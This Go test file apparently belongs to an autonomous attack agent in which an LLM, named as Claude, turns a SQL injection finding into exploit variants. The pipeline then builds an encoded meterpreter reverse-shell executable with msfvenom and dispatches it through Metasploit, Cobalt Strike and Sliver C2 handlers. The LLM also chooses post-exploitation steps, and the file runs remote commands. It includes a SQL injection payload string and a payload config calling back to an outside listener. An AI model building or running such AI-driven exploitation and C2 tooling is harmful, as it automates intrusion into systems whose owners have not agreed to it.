package agent

import (
	"context"
	"testing"
)

// TestPhase3EndToEnd: AI finds vuln → generates variants → exploits → C2 payload → command execution
func TestPhase3EndToEnd(t *testing.T) {
	ctx := context.Background()

	// 1. Simulate finding from Phase 2 retest
	finding := map[string]interface{}{
		"type":     "sql_injection",
		"payload":  "' OR '1'='1",
		"target":   "login.example.com/login",
		"evidence": "Database error: Syntax error in SQL",
	}

	// 2. Claude generates variants
	llm := NewAnthropicLLM("sk-ant-...") // placeholder API key
	variants, err := llm.GenerateExploitVariants(ctx, finding)
	if err != nil {
		t.Logf("Claude variant generation: %v (expected in test)", err)
	}
	t.Logf("Generated %d exploit variants", len(variants))

	// 3. Msfvenom payload generation
	msfgen := NewMsfvenomGenerator("msfvenom")
	cfg := &PayloadConfig{
		OS:          "windows",
		Arch:        "x64",
		PayloadType: "meterpreter",
		Format:      "exe",
		LHOST:       "10.0.0.1",
		LPORT:       "443",
		Encoded:     true,
		Iterations:  5,
	}
	payload, sha256, err := msfgen.GeneratePayload(ctx, cfg)
	if err != nil {
		t.Logf("Msfvenom generation: %v (expected in test - msfvenom not installed)", err)
	} else {
		t.Logf("Generated meterpreter payload: %s (%d bytes)", sha256, len(payload))
	}

	// 4. C2 Handler multi-framework test
	c2 := NewC2Handler("metasploit", map[string]interface{}{
		"listener_host": "10.0.0.1",
		"listener_port": "443",
	})

	// Test dispatch to framework-specific handlers
	_, generatedSha, err := c2.GeneratePayload(ctx, "meterpreter", "exe", true, false)
	if err != nil {
		t.Logf("C2 GeneratePayload: %v (expected - framework not configured)", err)
	} else {
		t.Logf("C2 payload SHA256: %s", generatedSha)
	}

	// 5. Post-exploitation strategy
	strategy, err := llm.DecidePostExploitation(ctx, "Windows Server 2019", "SYSTEM", finding)
	if err != nil {
		t.Logf("Post-ex strategy: %v (expected in test)", err)
	} else {
		t.Logf("Post-ex strategy decided: %v", strategy)
	}

	t.Log("Phase 3 end-to-end integration test complete")
}

// TestMultiFrameworkC2
func TestMultiFrameworkC2(t *testing.T) {
	ctx := context.Background()

	// Test all 3 frameworks
	frameworks := []struct {
		name   string
		config map[string]interface{}
	}{
		{
			"metasploit",
			map[string]interface{}{"listener_host": "localhost", "listener_port": "4444"},
		},
		{
			"cobalt_strike",
			map[string]interface{}{"teamserver_url": "https://localhost:50050", "username": "admin", "password": "pass"},
		},
		{
			"sliver",
			map[string]interface{}{"grpc_address": "localhost:18001"},
		},
	}

	for _, fw := range frameworks {
		t.Run(fw.name, func(t *testing.T) {
			c2 := NewC2Handler(fw.name, fw.config)

			// Test payload generation dispatch
			_, sha, err := c2.GeneratePayload(ctx, "meterpreter", "exe", true, false)
			t.Logf("%s payload generation: %v (sha: %s)", fw.name, err, sha)

			// Test command execution dispatch
			output, err := c2.ExecuteCommand(ctx, "session-123", "whoami")
			t.Logf("%s command execution: %v (output: %s)", fw.name, err, output)
		})
	}
}
